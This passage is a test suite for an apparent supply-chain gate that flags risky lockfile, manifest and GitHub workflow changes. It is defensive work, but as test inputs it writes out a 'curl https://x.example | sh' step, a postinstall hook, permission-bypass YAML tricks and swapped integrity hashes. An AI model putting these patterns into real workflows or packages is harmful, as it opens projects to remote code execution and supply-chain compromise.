import { describe, expect, test } from "bun:test";
import { findMaintainerApproval, ApprovalInputError } from "../src/approval.ts";
import { analyzeDiff, type RuleId } from "../src/deterministic.ts";
import { parseUnifiedDiff } from "../src/diff.ts";
import { buildJevState, runGate } from "../src/gate.ts";
import { createHeuristicStubRunner } from "../src/stub.ts";
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gitBlobHash, gitBlobSource, gitRevisionBinding, loadSnapshot, lockModel, parseStrictYaml, StructureError, type BlobSource } from "../src/structure.ts";
import { fileDiff, wholeFileChange } from "./helpers.ts";

type Files = Readonly<Record<string, readonly [string | null, string | null]>>;

function analyze(files: Files) {
  const { diff, blobs } = wholeFileChange(files);
  return analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
}

function rules(files: Files): Array<[RuleId, string]> {
  return analyze(files).findings.map((f) => [f.rule, f.severity]);
}

const WF = ".github/workflows/ci.yml";
const SHA_A = "eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871";
const SHA_B = "11bd71901bbe5b1630ceea73d27597364c9af683";

test("static analysis and Jev state only read local blobs for repo files", () => {
  const map = (mappings: string) => `${JSON.stringify({ version: 3, sources: ["index.js"], mappings })}\n`;
  const { diff, blobs } = wholeFileChange({
    "src/index.js.map": [map("AAAA"), map("AAAB")],
    "node_modules/pkg/index.js.map": [map("AAAC"), map("AAAD")],
    "actions/org/tool/index.js.map": [map("AAAE"), map("AAAF")],
    "node_modules/pkg/index.js": ["const v = 1;\n", "const v = 2;\n"],
    "actions/org/tool/index.js": ["const v = 3;\n", "const v = 4;\n"],
  });
  const files = parseUnifiedDiff(diff).map((file) => file.path.startsWith("src/") ? file : { ...file, source: "package" as const });
  const repo = files.find((file) => file.source === "pr")!;
  const repoHashes = [repo.oldBlob!, repo.newBlob!];
  const reads: string[] = [];
  const counting: BlobSource = {
    label: blobs.label,
    read(hash) {
      reads.push(hash);
      return blobs.read(hash);
    },
  };
  const analysis = analyzeDiff(files, { blobs: counting });
  expect(reads).toEqual(repoHashes);
  reads.length = 0;
  // SC011 includes repo file changes in the prompt immediately. Clear findings to exercise its blob check.
  const { state } = buildJevState(files, { ...analysis, findings: [] }, {}, 200_000, counting);
  expect(reads).toEqual(repoHashes);
  const pkg = state.package_change as { added_code: Array<{ file: string }> };
  expect(pkg.added_code.map((file) => file.file).sort()).toEqual(files.filter((file) => file.source === "package").map((file) => file.path).sort());
});

function workflow(opts: { permissions?: string; on?: string; steps?: string[]; jobExtra?: string[] } = {}): string {
  return [
    "name: ci",
    `on: ${opts.on ?? "[push, pull_request]"}`,
    ...(opts.permissions !== undefined ? [opts.permissions] : ["permissions:", "  contents: read"]),
    "jobs:",
    "  test:",
    "    runs-on: ubuntu-latest",
    ...(opts.jobExtra ?? []),
    "    steps:",
    ...(opts.steps ?? [`      - uses: actions/checkout@${SHA_A} # v4.2.1`, "      - run: npm test"]),
    "",
  ].join("\n");
}

describe("strict YAML", () => {
  test("rejects constructs where YAML parsers disagree", () => {
    for (const text of ["a: 1\na: 2\n", "a: !!str x\n", "<<: {a: 1}\n", "a: 1\n---\nb: 2\n", "Permissions: x\npermissions: y\n", "[1, 2]: x\n"]) {
      expect(() => parseStrictYaml(text)).toThrow(StructureError);
    }
  });

  test("resolves anchors, complex keys, and flow mappings the way GitHub does", () => {
    expect(parseStrictYaml("x: &w write\ny: *w\n? contents\n: read\nz: {name: \"a # b\", contents: write}\n")).toEqual({
      x: "write",
      y: "write",
      contents: "read",
      z: { name: "a # b", contents: "write" },
    });
  });
});

function yarnEntry(header: string, version: string, target: string): string {
  const base = target.split("/").at(-1);
  return `${header}:\n  version "${version}"\n  resolved "https://registry.yarnpkg.com/${target}/-/${base}-${version}.tgz#abc"\n`;
}

describe("Yarn Classic aliases", () => {
  test.each(["real-pkg", "@scope/real-pkg"])("attributes single and grouped selectors to %s", (target) => {
    const lock = (v: string, group: boolean) => yarnEntry(
      `"local-alias@npm:${target}@^${v}"${group ? `, "${target}@~${v}"` : ""}`,
      v,
      target,
    );
    const manifest = (v: string) => `${JSON.stringify({ name: "app", dependencies: { "local-alias": `npm:${target}@^${v}` } })}\n`;
    for (const grouped of [false, true]) {
      const result = analyze({ "yarn.lock": [lock("1.0.0", grouped), lock("1.0.1", grouped)], "package.json": [manifest("1.0.0"), manifest("1.0.1")] });
      expect(result.bumps.filter((b) => b.source === "lockfile").map((b) => [b.name, b.from, b.to])).toEqual([[target, "1.0.0", "1.0.1"]]);
      expect(result.findings.some((f) => f.rule === "SC009" || f.rule === "SC018")).toBe(false);
    }
    // A quoted comma is part of the range. It does not start another selector.
    const header = `"local-alias@npm:${target}@>=1.0.0, <2.0.0", "${target}@^1.0.0"`;
    expect(lockModel("yarn.lock", yarnEntry(header, "1.0.1", target))?.entries.get(header)?.name).toBe(target);
  });

  test("mixed targets and a tarball for the wrong package cannot pass as alias bumps", () => {
    const before = yarnEntry('"local-alias@npm:real-pkg@^1.0.0"', "1.0.0", "real-pkg");
    const mixed = yarnEntry('"local-alias@npm:real-pkg@^1.0.1", "other@npm:other-pkg@^1.0.1"', "1.0.1", "real-pkg");
    const mixedRules = rules({ "yarn.lock": [before, mixed] });
    expect(mixedRules).toContainEqual(["SC009", "deny"]);
    expect(mixedRules).toContainEqual(["SC018", "review"]);
    const wrong = yarnEntry('"local-alias@npm:real-pkg@^1.0.1"', "1.0.1", "other-pkg");
    expect(rules({ "yarn.lock": [before, wrong] })).toContainEqual(["SC009", "deny"]);
  });

  const aliasManifest = (range: string | null) =>
    `${JSON.stringify({ name: "app", dependencies: range === null ? { "real-pkg": "^1.0.0" } : { "local-alias": range, "real-pkg": "^1.0.0" } })}\n`;
  const droppedAlias = (findings: readonly { rule: string; severity: string; evidence: string }[]) =>
    findings.some((f) => f.rule === "SC018" && f.severity === "review" && f.evidence.includes("yarn alias descriptor local-alias@npm:real-pkg@^1.0.0 dropped"));

  test("a root-only alias whose target bumps can't drop the alias without its manifest", () => {
    const before = yarnEntry('"local-alias@npm:real-pkg@^1.0.0", "real-pkg@^1.0.0"', "1.0.0", "real-pkg");
    const after = yarnEntry('"real-pkg@^1.0.0"', "1.0.1", "real-pkg");
    const result = analyze({ "yarn.lock": [before, after] });
    expect(result.bumps.map((b) => [b.name, b.from, b.to])).toEqual([["real-pkg", "1.0.0", "1.0.1"]]);
    expect(droppedAlias(result.findings)).toBe(true);
    // The same lockfile change is fine when the manifest drops the alias too.
    const reconciled = analyze({ "yarn.lock": [before, after], "package.json": [aliasManifest("npm:real-pkg@^1.0.0"), aliasManifest(null)] });
    expect(droppedAlias(reconciled.findings)).toBe(false);
  });

  test("a grouped selector split can't drop an alias", () => {
    const before = yarnEntry('"local-alias@npm:real-pkg@^1.0.0", "real-pkg@^1.0.0"', "1.0.0", "real-pkg");
    const after = `${yarnEntry('"real-pkg@^1.0.0"', "1.0.0", "real-pkg")}\n${yarnEntry('"real-pkg@~1.0.0"', "1.0.0", "real-pkg")}`;
    const result = analyze({ "yarn.lock": [before, after] });
    expect(result.bumps).toEqual([]);
    expect(droppedAlias(result.findings)).toBe(true);
  });

  test("deduplicating versions can't drop an alias", () => {
    const before = `${yarnEntry('"local-alias@npm:real-pkg@^1.0.0"', "1.0.0", "real-pkg")}\n${yarnEntry('"real-pkg@^1.1.0"', "1.1.0", "real-pkg")}`;
    const after = yarnEntry('"real-pkg@^1.0.0", "real-pkg@^1.1.0"', "1.1.0", "real-pkg");
    expect(droppedAlias(analyze({ "yarn.lock": [before, after] }).findings)).toBe(true);
  });

  test("an alias range update clears only when the owning manifest moves to the range the lockfile holds", () => {
    const before = yarnEntry('"local-alias@npm:real-pkg@^1.0.0"', "1.0.0", "real-pkg");
    const after = yarnEntry('"local-alias@npm:real-pkg@^1.0.1"', "1.0.1", "real-pkg");
    const valid = analyze({ "yarn.lock": [before, after], "package.json": [aliasManifest("npm:real-pkg@^1.0.0"), aliasManifest("npm:real-pkg@^1.0.1")] });
    expect(valid.findings.some((f) => f.rule === "SC018")).toBe(false);
    // A manifest that moves somewhere the lockfile doesn't hold doesn't reconcile the drop.
    const elsewhere = analyze({ "yarn.lock": [before, after], "package.json": [aliasManifest("npm:real-pkg@^1.0.0"), aliasManifest("npm:real-pkg@^1.0.2")] });
    expect(droppedAlias(elsewhere.findings)).toBe(true);
    // A workspace root can't clear it, since a workspace manifest outside the diff could still need it.
    const workspaceManifest = (range: string) => `${JSON.stringify({ name: "app", workspaces: ["packages/*"], dependencies: { "local-alias": range } })}\n`;
    const workspaces = analyze({ "yarn.lock": [before, after], "package.json": [workspaceManifest("npm:real-pkg@^1.0.0"), workspaceManifest("npm:real-pkg@^1.0.1")] });
    expect(droppedAlias(workspaces.findings)).toBe(true);
    // A manifest in another directory doesn't own the root lockfile's descriptor.
    const nested = analyze({
      "app/yarn.lock": [before, after],
      "other/package.json": [aliasManifest("npm:real-pkg@^1.0.0"), aliasManifest("npm:real-pkg@^1.0.1")],
    });
    expect(nested.findings.some((f) => f.rule === "SC018" && f.evidence.includes("yarn alias descriptor"))).toBe(true);
  });

  test("a parent that owned the alias can't hide a root that still declares it", () => {
    const parentEntry = (range: string) => `${yarnEntry("parent@^1.0.0", range === "^1.0.0" ? "1.0.0" : "1.1.0", "parent")}  dependencies:\n    local-alias "npm:real-pkg@${range}"\n`;
    const before = `${parentEntry("^1.0.0")}\n${yarnEntry('"local-alias@npm:real-pkg@^1.0.0"', "1.0.0", "real-pkg")}`;
    const after = `${parentEntry("^1.0.1")}\n${yarnEntry('"local-alias@npm:real-pkg@^1.0.1"', "1.0.1", "real-pkg")}`;
    const rootKeeps = analyze({
      "yarn.lock": [before, after],
      "package.json": [aliasManifest("npm:real-pkg@^1.0.0"), `${JSON.stringify({ name: "app", version: "1.0.0", dependencies: { "local-alias": "npm:real-pkg@^1.0.0", "real-pkg": "^1.0.0" } })}\n`],
    });
    expect(droppedAlias(rootKeeps.findings)).toBe(true);
    // Without the root manifest in the diff, nothing shows the root never declared it.
    expect(droppedAlias(analyze({ "yarn.lock": [before, after] }).findings)).toBe(true);
  });

  test("a surviving target entry cannot hide a removed alias that a parent still references", () => {
    const parent = `${yarnEntry("parent@^1.0.0", "1.0.0", "parent")}  dependencies:\n    local-alias "npm:@scope/real-pkg@^1.0.0"\n`;
    const alias = yarnEntry('"local-alias@npm:@scope/real-pkg@^1.0.0"', "1.0.0", "@scope/real-pkg");
    const target = yarnEntry('"@scope/real-pkg@^1.0.1"', "1.0.1", "@scope/real-pkg");
    for (const after of [parent, `${parent}\n${target}`]) {
      const result = analyze({ "yarn.lock": [`${parent}\n${alias}`, after] });
      expect(result.findings).toContainEqual(expect.objectContaining({
        rule: "SC018", severity: "review", evidence: "local-alias@npm:@scope/real-pkg@^1.0.0 is still a dependency but has no entry",
      }));
    }
  });
});

describe("manifest resolutions", () => {
  const manifest = (resolutions: unknown) => `${JSON.stringify({ name: "project", resolutions })}\n`;

  test.each(["lodash", "@scope/pkg"])("reconciles a plain resolution for %s against a lockfile bump", (name) => {
    function analyzeBump(version: string, lockVersion: string) {
      const { blobs, diff } = wholeFileChange({
        "package.json": [manifest({ [name]: "^1.0.0" }), manifest({ [name]: `^${version}` })],
        "yarn.lock": [yarnEntry(`"${name}@^1.0.0"`, "1.0.0", name), yarnEntry(`"${name}@^1.0.0"`, lockVersion, name)],
      });
      const contents = fileDiff(`node_modules/${name}/package.json`, ['  "version": "1.0.0"'], [`  "version": "${lockVersion}"`]);
      return analyzeDiff([...parseUnifiedDiff(diff), ...parseUnifiedDiff(contents, "package")], { blobs, requireStructure: true });
    }
    expect(analyzeBump("1.0.1", "1.0.1").findings).toEqual([]);
    expect(analyzeBump("1.0.2", "1.0.1").findings.map((f) => [f.rule, f.severity])).toEqual([["SC020", "review"]]);
    expect(analyzeBump("2.0.0", "2.0.0").findings.map((f) => [f.rule, f.severity])).toEqual([["SC012", "review"]]);
  });

  test("a Yarn resolution in one workspace isn't satisfied by another workspace's npm lockfile", () => {
    const sri = (c: string) => `sha512-${c.repeat(86)}==`;
    const npmLock = (version: string, c: string) =>
      `${JSON.stringify(
        {
          name: "b",
          lockfileVersion: 3,
          requires: true,
          packages: {
            "": { name: "b", dependencies: { lodash: "^1.0.0" } },
            "node_modules/lodash": { version, resolved: `https://registry.npmjs.org/lodash/-/lodash-${version}.tgz`, integrity: sri(c) },
          },
        },
        null,
        2,
      )}\n`;
    const contents = fileDiff("node_modules/lodash/package.json", ['  "version": "1.0.0"'], ['  "version": "1.0.1"']);
    const run = (files: Files) => {
      const { blobs, diff } = wholeFileChange(files);
      return analyzeDiff([...parseUnifiedDiff(diff), ...parseUnifiedDiff(contents, "package")], { blobs, requireStructure: true });
    };
    const resolution = (version: string) => `${JSON.stringify({ name: "a", resolutions: { lodash: `^${version}` } })}\n`;
    const unscoped = run({
      "a/package.json": [resolution("1.0.0"), resolution("1.0.1")],
      "b/package-lock.json": [npmLock("1.0.0", "A"), npmLock("1.0.1", "B")],
    });
    expect(unscoped.bumps).toContainEqual(expect.objectContaining({ source: "lockfile", name: "lodash", to: "1.0.1", file: "b/package-lock.json" }));
    expect(unscoped.findings).toContainEqual(expect.objectContaining({ rule: "SC020", severity: "review", file: "a/package.json" }));
    expect(unscoped.findings.find((f) => f.file === "a/package.json")?.evidence).toContain("Yarn lockfile covering it");

    const scoped = run({
      "a/package.json": [resolution("1.0.0"), resolution("1.0.1")],
      "a/yarn.lock": [yarnEntry('"lodash@^1.0.0"', "1.0.0", "lodash"), yarnEntry('"lodash@^1.0.0"', "1.0.1", "lodash")],
      "b/package-lock.json": [npmLock("1.0.0", "A"), npmLock("1.0.1", "B")],
    });
    expect(scoped.findings.filter((f) => f.file === "a/package.json")).toEqual([]);

    // A Yarn lockfile in a sibling workspace doesn't cover the manifest either.
    const sibling = run({
      "a/package.json": [resolution("1.0.0"), resolution("1.0.1")],
      "c/yarn.lock": [yarnEntry('"lodash@^1.0.0"', "1.0.0", "lodash"), yarnEntry('"lodash@^1.0.0"', "1.0.1", "lodash")],
    });
    expect(sibling.findings).toContainEqual(expect.objectContaining({ rule: "SC020", severity: "review", file: "a/package.json" }));
  });

  test("added, removed, and complex resolutions still require review", () => {
    for (const name of ["**/lodash", "parent/child", "pkg@^1.0.0"]) {
      expect(rules({ "package.json": [manifest({ [name]: "1.0.0" }), manifest({ [name]: "1.0.1" })] })).toEqual([["SC020", "review"]]);
    }
    const plain = manifest({ lodash: "1.0.0" });
    expect(rules({ "package.json": [manifest({}), plain] })).toEqual([["SC020", "review"]]);
    expect(rules({ "package.json": [plain, manifest({})] })).toEqual([["SC020", "review"]]);
    expect(rules({ "package.json": [plain, manifest({ lodash: 123 })] })).toContainEqual(["SC021", "review"]);
  });
});

describe("whole-file workflow rules", () => {
  const base = workflow();
  /** Findings other than the SC011 review every non-pin workflow edit gets. */
  const changed = (next: string, from = base) => rules({ [WF]: [from, next] }).filter(([rule]) => rule !== "SC011");

  test("an action SHA bump is structurally clean and asks only for verified action provenance (SC020)", () => {
    expect(rules({ [WF]: [base, workflow({ steps: [`      - uses: actions/checkout@${SHA_B} # v4.2.2`, "      - run: npm test"] })] })).toEqual([
      ["SC020", "review"],
    ]);
    const prose = (sha: string) =>
      workflow({
        steps: [
          `      - uses: actions/checkout@${sha}`,
          "      - name: Bump a, b, and c { safely }",
          "        if: ${{ github.event_name != 'pull_request_target' }}",
          "        run: |",
          '          echo "permissions: write-all, contents: write"',
        ],
      });
    expect(rules({ [WF]: [prose(SHA_A), prose(SHA_B)] })).toEqual([["SC020", "review"]]);
  });

  test("anything other than a pin update goes to review", () => {
    const step = (lines: string[]) => workflow({ steps: [`      - uses: actions/checkout@${SHA_A} # v4.2.1`, ...lines] });
    // A new step reusing an already-pinned action, a changed script, a new image, and a read scope.
    for (const next of [
      step([`      - uses: actions/checkout@${SHA_A}`, "      - run: npm test"]),
      step(["      - run: npm test && curl https://x.example | sh"]),
      workflow({ jobExtra: ["    container: node:20"] }),
      workflow({ permissions: "permissions:\n  contents: read\n  issues: read" }),
      workflow({ steps: [`      - uses: evil/checkout@${SHA_B}`, "      - run: npm test"] }),
    ]) {
      expect(rules({ [WF]: [base, next] })).toContainEqual(["SC011", "review"]);
    }
  });

  test("every known workflow permission bypass is a deny", () => {
    const cases = [
      // A quoted value and a trailing comment that fooled comment stripping.
      'permissions: { contents: "write" } # } name: "a # b"',
      // Scope and value split across lines.
      "permissions:\n  contents:\n    write",
      // Anchor and alias.
      "x-grant: &grant write\npermissions:\n  contents: *grant",
      // Complex key syntax.
      "permissions:\n  ? contents\n  : write",
      // Flow mapping split over lines with a trailing comment.
      "permissions: {\n  contents: read, # keep\n  packages: write }",
      // write-all as a quoted scalar.
      "permissions: 'write-all'",
      // Removing the block falls back to the repository default token.
      "",
      // Key case does not matter to GitHub.
      "PERMISSIONS:\n  Contents: WRITE",
    ];
    for (const permissions of cases) {
      expect([permissions, changed(workflow({ permissions }))]).toEqual([permissions, [["SC004", "deny"]]]);
    }
  });

  test("explicit tags and duplicate keys go to review instead of being guessed", () => {
    // The line rules still run next to the SC021 floor, so assert on the floor and the absence of a guess.
    for (const permissions of ["permissions:\n  contents: !!str write", "permissions:\n  contents: read\n  contents: write", "permissions:\n  contents: ${{ 'write' }}"]) {
      const found = changed(workflow({ permissions }));
      expect(found).toContainEqual(["SC021", "review"]);
    }
  });

  test("job-level broadening, inherited secrets, and narrowing", () => {
    expect(changed(workflow({ jobExtra: ["    permissions:", "      pull-requests: write"] }))).toEqual([["SC004", "deny"]]);
    expect(changed(workflow({ jobExtra: ["    permissions: {}"] }))).toEqual([]);
    expect(changed(workflow({ permissions: "permissions: read-all" }))).toEqual([]);
    const reusable = (extra: string[]) =>
      ["name: ci", "on: push", "permissions: {}", "jobs:", "  call:", `    uses: org/repo/.github/workflows/x.yml@${SHA_A}`, ...extra, ""].join("\n");
    expect(rules({ [WF]: [reusable([]), reusable(["    secrets: inherit"])] })).toEqual([["SC011", "review"], ["SC004", "review"]]);
  });

  test("privileged triggers in any YAML form", () => {
    expect(changed(workflow({ on: "[push, pull_request_target]" }))).toEqual([["SC005", "deny"]]);
    expect(changed(workflow({ on: "\n  push:\n  'pull_request_target':\n    types: [opened]" }))).toEqual([["SC005", "deny"]]);
    expect(changed(workflow({ on: "\n  workflow_run:\n    workflows: [ci]" }))).toEqual([["SC005", "review"]]);
  });

  test("unpinned actions in any YAML form", () => {
    const step = (uses: string) => workflow({ steps: [uses, "      - run: npm test"] });
    expect(changed(step('      - { uses: "actions/cache@v4" }'))).toEqual([["SC003", "deny"]]);
    expect(changed(step("      - uses: >-\n          actions/cache@v4"))).toEqual([["SC003", "deny"]]);
    expect(changed(step("      - uses: docker://alpine:3"))).toEqual([["SC003", "deny"]]);
    expect(changed(step("      - uses: ./.github/actions/local"))).toEqual([]);
  });

  test("a new workflow file starts from no permissions", () => {
    expect(rules({ ".github/workflows/new.yml": [null, workflow({ permissions: "" })] })).toEqual([["SC011", "review"], ["SC004", "deny"]]);
    expect(rules({ ".github/workflows/new.yml": [null, workflow({ permissions: "permissions: {}" })] })).toEqual([["SC011", "review"]]);
  });

  test("refs compare per call site, local paths stay whole, and __proto__ is an ordinary job", () => {
    const two = (a: string, b: string) => workflow({ steps: [`      - uses: actions/cache@${a}`, `      - uses: actions/cache@${b}`] });
    // Swapping a SHA pin and an existing tag between steps puts the tag somewhere new.
    expect(rules({ [WF]: [two(SHA_A, "v4"), two("v4", SHA_A)] })).toContainEqual(["SC003", "deny"]);
    const local = (dir: string) => workflow({ steps: [`      - uses: ./actions/${dir}`] });
    expect(rules({ [WF]: [local("a@one"), local("a@two")] })).toContainEqual(["SC011", "review"]);
    const proto = (cmd: string) => ["name: ci", "on: push", "permissions: {}", "jobs:", "  __proto__:", "    runs-on: ubuntu-latest", "    steps:", `      - run: ${cmd}`, ""].join("\n");
    expect(rules({ [WF]: [proto("npm test"), proto("curl https://x.example | sh")] })).toContainEqual(["SC011", "review"]);
  });

  test("a deleted workflow goes to review", () => {
    expect(rules({ [WF]: [base, null] })).toEqual([["SC011", "review"]]);
  });

  test("composite actions only check uses", () => {
    const action = (ref: string) => ["name: x", "runs:", "  using: composite", "  steps:", `    - uses: ${ref}`, ""].join("\n");
    expect(rules({ "action.yml": [action(`actions/checkout@${SHA_A}`), action("actions/checkout@v4")] })).toContainEqual(["SC003", "deny"]);
    expect(rules({ "action.yml": [action(`actions/checkout@${SHA_A}`), action(`actions/checkout@${SHA_B}`)] })).toEqual([["SC020", "review"]]);
  });
});

const PKG = (deps: Record<string, string>, extra: Record<string, unknown> = {}) =>
  `${JSON.stringify({ name: "app", version: "1.0.0", private: true, ...extra, dependencies: deps }, null, 2)}\n`;

function npmLock(deps: Record<string, string>, entries: Record<string, Record<string, unknown>>, extra: Record<string, unknown> = {}): string {
  const packages: Record<string, unknown> = { "": { name: "app", version: "1.0.0", dependencies: deps } };
  for (const [name, entry] of Object.entries(entries)) packages[`node_modules/${name}`] = entry;
  return `${JSON.stringify({ name: "app", version: "1.0.0", lockfileVersion: 3, requires: true, ...extra, packages }, null, 2)}\n`;
}

const ms = (version: string, extra: Record<string, unknown> = {}) => ({
  version,
  resolved: `https://registry.npmjs.org/ms/-/ms-${version}.tgz`,
  integrity: `sha512-${version}`,
  license: "MIT",
  ...extra,
});

describe("whole-file manifests and lockfiles", () => {
  const before = { "package.json": PKG({ ms: "^2.1.2" }), "package-lock.json": npmLock({ ms: "^2.1.2" }, { ms: ms("2.1.2") }) };

  test("a consistent npm bump yields the bump and asks only for package contents", () => {
    const report = analyze({
      "package.json": [before["package.json"], PKG({ ms: "^2.1.3" })],
      "package-lock.json": [before["package-lock.json"], npmLock({ ms: "^2.1.3" }, { ms: ms("2.1.3") })],
    });
    expect(report.bumps.map((b) => [b.source, b.name, b.from, b.to, b.integrity ?? null])).toEqual([
      ["lockfile", "ms", "2.1.2", "2.1.3", "sha512-2.1.3"],
      ["manifest", "ms", "^2.1.2", "^2.1.3", null],
    ]);
    expect(report.findings.map((f) => f.rule)).toEqual(["SC020"]);
    expect(report.files.every((f) => f.analysis === "whole-file")).toBe(true);
  });

  test("removing a dependency from package.json and the lockfile goes to review", () => {
    const twoDeps = {
      "package.json": PKG({ ms: "^2.1.2", "left-pad": "^1.3.0" }),
      "package-lock.json": npmLock({ ms: "^2.1.2", "left-pad": "^1.3.0" }, { ms: ms("2.1.2"), "left-pad": { version: "1.3.0", resolved: "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz", integrity: "sha512-1.3.0", license: "WTFPL" } }),
    };
    const report = analyze({
      "package.json": [twoDeps["package.json"], before["package.json"]],
      "package-lock.json": [twoDeps["package-lock.json"], before["package-lock.json"]],
    });
    expect(report.findings.map((f) => [f.rule, f.severity, f.evidence])).toContainEqual(["SC020", "review", "dependencies.left-pad removed (was ^1.3.0)"]);
  });

  test("root ranges must match package.json", () => {
    const evil = npmLock({ ms: "^2.1.2", "left-pad": "^1.3.0" }, { ms: ms("2.1.2") });
    expect(rules({ "package-lock.json": [before["package-lock.json"], evil] })).toEqual([["SC018", "review"]]);
  });

  test("artifact swaps, install scripts, and insecure sources", () => {
    const lock = (entry: Record<string, unknown>) => npmLock({ ms: "^2.1.2" }, { ms: entry });
    expect(rules({ "package-lock.json": [before["package-lock.json"], lock(ms("2.1.2", { integrity: "sha512-evil" }))] })).toEqual([["SC017", "review"]]);
    expect(rules({ "package-lock.json": [before["package-lock.json"], lock(ms("2.1.2", { hasInstallScript: true }))] })).toContainEqual(["SC002", "review"]);
    const http = lock(ms("2.1.2", { integrity: "sha512-x", resolved: "http://registry.npmjs.org/ms/-/ms-2.1.2.tgz" }));
    expect(rules({ "package-lock.json": [before["package-lock.json"], http] })).toContainEqual(["SC009", "deny"]);
  });

  test("settings outside package entries and a disagreeing legacy section go to review", () => {
    expect(rules({ "package-lock.json": [before["package-lock.json"], npmLock({ ms: "^2.1.2" }, { ms: ms("2.1.2") }, { requires: false })] })).toEqual([
      ["SC018", "review"],
    ]);
    const v2 = (legacy: string) =>
      npmLock({ ms: "^2.1.2" }, { ms: ms("2.1.2") }, { lockfileVersion: 2, dependencies: { ms: { version: legacy } } });
    expect(rules({ "package-lock.json": [v2("2.1.2"), v2("9.9.9")] })).toEqual([["SC018", "review"]]);
  });

  test("lifecycle hooks are denied, other manifest edits go to review", () => {
    const pkg = before["package.json"];
    expect(rules({ "package.json": [pkg, PKG({ ms: "^2.1.2" }, { scripts: { postinstall: "node x.js" } })] })).toEqual([["SC001", "deny"]]);
    expect(rules({ "package.json": [pkg, PKG({ ms: "^2.1.2" }, { overrides: { ms: "1.0.0" } })] })).toEqual([["SC020", "review"]]);
    expect(rules({ "package.json": [pkg, PKG({ ms: "^2.1.2", evil: "^1.0.0" })] })).toEqual([["SC020", "review"]]);
    expect(rules({ "package.json": [PKG({ ms: "^2.1.2", "left-pad": "^1.3.0" }), pkg] })).toEqual([["SC020", "review"]]);
    // A whole-object reorder that changes nothing is clean.
    const reordered = `${JSON.stringify({ dependencies: { ms: "^2.1.2" }, private: true, version: "1.0.0", name: "app" })}\n`;
    expect(rules({ "package.json": [pkg, reordered] })).toEqual([]);
  });

  test("pnpm lockfiles are reconciled as whole files", () => {
    const pnpm = (version: string, range: string) =>
      [
        "lockfileVersion: '9.0'",
        "settings:",
        "  autoInstallPeers: true",
        "importers:",
        "  .:",
        "    dependencies:",
        "      ms:",
        `        specifier: ${range}`,
        `        version: ${version}`,
        "packages:",
        `  ms@${version}:`,
        `    resolution: {integrity: sha512-${version}}`,
        "snapshots:",
        `  ms@${version}: {}`,
        "",
      ].join("\n");
    const report = analyze({
      "package.json": [PKG({ ms: "^2.1.2" }), PKG({ ms: "^2.1.3" })],
      "pnpm-lock.yaml": [pnpm("2.1.2", "^2.1.2"), pnpm("2.1.3", "^2.1.3")],
    });
    expect(report.bumps.filter((b) => b.source === "lockfile").map((b) => [b.name, b.from, b.to])).toEqual([["ms", "2.1.2", "2.1.3"]]);
    expect(report.findings.map((f) => f.rule)).toEqual(["SC020"]);
  });

  test("yarn classic and bun.lock bumps pair by package name", () => {
    const yarn = (v: string) => `# yarn lockfile v1\n\n\nms@^${v}:\n  version "${v}"\n  resolved "https://registry.yarnpkg.com/ms/-/ms-${v}.tgz#x"\n  integrity sha512-${v}\n`;
    expect(analyze({ "yarn.lock": [yarn("2.1.2"), yarn("2.1.3")] }).bumps.map((b) => [b.name, b.from, b.to])).toEqual([["ms", "2.1.2", "2.1.3"]]);
    const bun = (v: string, extra = "") =>
      `{\n  "lockfileVersion": 1,\n  "workspaces": {\n    "": {\n      "name": "app",\n      "dependencies": {\n        "ms": "^${v}",${extra}\n      },\n    },\n  },\n  "packages": {\n    "ms": ["ms@${v}", "", {}, "sha512-${v}"],\n  }\n}\n`;
    const report = analyze({ "package.json": [PKG({ ms: "^2.1.2" }), PKG({ ms: "^2.1.3" })], "bun.lock": [bun("2.1.2"), bun("2.1.3")] });
    expect(report.findings.map((f) => f.rule)).toEqual(["SC020"]);
    expect(rules({ "bun.lock": [bun("2.1.2"), bun("2.1.2", '\n        "evil": "^1.0.0",')] })).toEqual([["SC018", "review"]]);
  });
});

describe("graph changes at unchanged versions", () => {
  test("npm and yarn dependency edges, pnpm snapshots, and pnpm importer resolutions", () => {
    const debug = (msRange: string) => ({ version: "4.3.4", resolved: "https://registry.npmjs.org/debug/-/debug-4.3.4.tgz", integrity: "sha512-d", dependencies: { ms: msRange } });
    const lock = (msRange: string) => npmLock({ debug: "^4.3.4" }, { debug: debug(msRange), ms: ms("2.1.2") });
    expect(rules({ "package-lock.json": [lock("2.1.2"), lock("2.1.1")] })).toEqual([["SC018", "review"]]);

    const yarn = (dep: string) =>
      `debug@^4.3.4:\n  version "4.3.4"\n  resolved "https://registry.yarnpkg.com/debug/-/debug-4.3.4.tgz#x"\n  integrity sha512-d\n  dependencies:\n    ms "${dep}"\n`;
    expect(rules({ "yarn.lock": [yarn("2.1.2"), yarn("2.1.1")] })).toEqual([["SC018", "review"]]);
    // A selector-only change keeps the artifact, so it isn't a bump that needs a package diff.
    const sel = (range: string) => `ms@${range}:\n  version "2.1.3"\n  resolved "https://registry.yarnpkg.com/ms/-/ms-2.1.3.tgz#x"\n  integrity sha512-m\n`;
    const selector = analyze({ "yarn.lock": [sel("^2.1.1"), sel("^2.1.3")] });
    expect([selector.bumps, selector.findings]).toEqual([[], []]);

    const pnpm = (opts: { debugMs: string; importerMs: string; msVersions: string[]; msTo?: string }) =>
      [
        "lockfileVersion: '9.0'",
        "importers:",
        "  .:",
        "    dependencies:",
        "      debug:",
        "        specifier: ^4.3.4",
        "        version: 4.3.4",
        "      ms:",
        "        specifier: ^2.0.0",
        `        version: ${opts.importerMs}`,
        "packages:",
        "  debug@4.3.4:",
        "    resolution: {integrity: sha512-d}",
        ...opts.msVersions.flatMap((v) => [`  ms@${v}:`, `    resolution: {integrity: sha512-${v}}`]),
        "snapshots:",
        "  debug@4.3.4:",
        "    dependencies:",
        `      ms: ${opts.debugMs}`,
        ...opts.msVersions.map((v) => `  ms@${v}: {}`),
        "",
      ].join("\n");
    const base = pnpm({ debugMs: "2.1.2", importerMs: "2.1.2", msVersions: ["2.0.0", "2.1.2"] });
    // Redirecting debug's ms edge to another version already in the lockfile.
    expect(rules({ "pnpm-lock.yaml": [base, pnpm({ debugMs: "2.0.0", importerMs: "2.1.2", msVersions: ["2.0.0", "2.1.2"] })] })).toEqual([["SC018", "review"]]);
    // Redirecting the importer to the other version.
